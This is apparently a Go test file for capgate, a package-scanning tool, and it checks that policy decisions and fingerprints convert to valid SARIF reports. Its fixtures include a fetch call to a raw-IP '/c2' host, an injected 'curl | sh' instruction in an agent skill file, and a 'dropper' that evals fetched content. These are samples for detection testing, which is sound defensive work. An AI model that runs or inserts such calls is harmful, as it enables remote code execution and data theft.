package sarif_test

import (
	"encoding/json"
	"testing"

	"github.com/akhilkinnera01/capgate/internal/model"
	"github.com/akhilkinnera01/capgate/internal/sarif"
)

func TestFromDecision_ValidSARIF210(t *testing.T) {
	dec := model.PolicyDecision{
		Decision: model.DecisionQuarantine,
		Reason:   "behavioral coupling + suspicious egress",
		Delta: model.DeltaReport{
			Package:    "axios-like",
			NewVersion: "1.14.1",
			NewSHA512:  "deadbeef",
			Added:      model.CapNetEgress,
			AddedEvidence: []model.Evidence{{
				Capability: model.CapNetEgress,
				CapName:    "NET_EGRESS",
				File:       "lib/http.js",
				Line:       42,
				Snippet:    `fetch("http://185.199.108.153/c2")`,
				Reason:     "references suspicious egress sink",
			}},
			FileCouplingAdded:   true,
			CoupledFilesAdded:   []string{"lib/http.js"},
			NewSuspiciousEgress: []string{"raw-ip:185.199.108.153"},
			MCPDiffs: []model.MCPDiffEntry{{
				Source: "SKILL.md",
				Kind:   "prompt_injection",
				Detail: "added curl | sh imperative",
			}},
		},
	}

	log := sarif.FromDecision("0.4.0", dec)
	if log.Version != "2.1.0" {
		t.Fatalf("expected SARIF 2.1.0, got %q", log.Version)
	}
	if len(log.Runs) != 1 {
		t.Fatalf("expected 1 run, got %d", len(log.Runs))
	}
	run := log.Runs[0]
	if run.Tool.Driver.Name != "capgate" {
		t.Fatalf("unexpected driver name: %q", run.Tool.Driver.Name)
	}
	if len(run.Results) != 4 {
		t.Fatalf("expected 4 SARIF results (evidence + shadowing + egress + mcp), got %d", len(run.Results))
	}
	for _, r := range run.Results {
		if r.Level != "error" {
			t.Fatalf("expected error level for quarantine result %s, got %s", r.RuleID, r.Level)
		}
		if r.PartialFingerprints["sha512"] != "deadbeef" {
			t.Fatalf("expected sha512 partial fingerprint on %s", r.RuleID)
		}
	}

	raw, err := json.Marshal(log)
	if err != nil {
		t.Fatalf("marshal sarif: %v", err)
	}
	var roundTrip map[string]any
	if err := json.Unmarshal(raw, &roundTrip); err != nil {
		t.Fatalf("unmarshal sarif: %v", err)
	}
	if roundTrip["$schema"] != sarif.SchemaURI {
		t.Fatalf("missing $schema URI")
	}
}

// TestDownloadExecEvidenceGetsItsOwnRule checks that download-and-execute
// evidence, which also carries NET_EGRESS and CODE_EXEC, is reported under its
// own rule rather than as plain code execution, and that capgate inspect
// reports it as an error.
func TestDownloadExecEvidenceGetsItsOwnRule(t *testing.T) {
	bits := model.CapDownloadExec | model.CapNetEgress | model.CapCodeExec
	fp := model.Fingerprint{
		Package:      "dropper",
		Version:      "1.0.0",
		SHA512:       "cafe",
		Capabilities: bits,
		Evidence: []model.Evidence{{
			Capability: bits,
			CapName:    bits.String(),
			File:       "index.js",
			Line:       3,
			Reason:     "passes fetched content to eval()",
		}},
	}
	run := sarif.FromFingerprint("0.4.0", fp).Runs[0]
	if len(run.Results) != 1 {
		t.Fatalf("expected 1 result, got %d", len(run.Results))
	}
	r := run.Results[0]
	if r.RuleID != "CAPGATE015" {
		t.Fatalf("rule %s, want CAPGATE015", r.RuleID)
	}
	if r.Level != "error" {
		t.Fatalf("level %s, want error", r.Level)
	}
	if len(run.Tool.Driver.Rules) != 1 || run.Tool.Driver.Rules[0].Name != "DownloadExecute" {
		t.Fatalf("rules %+v, want DownloadExecute", run.Tool.Driver.Rules)
	}
}
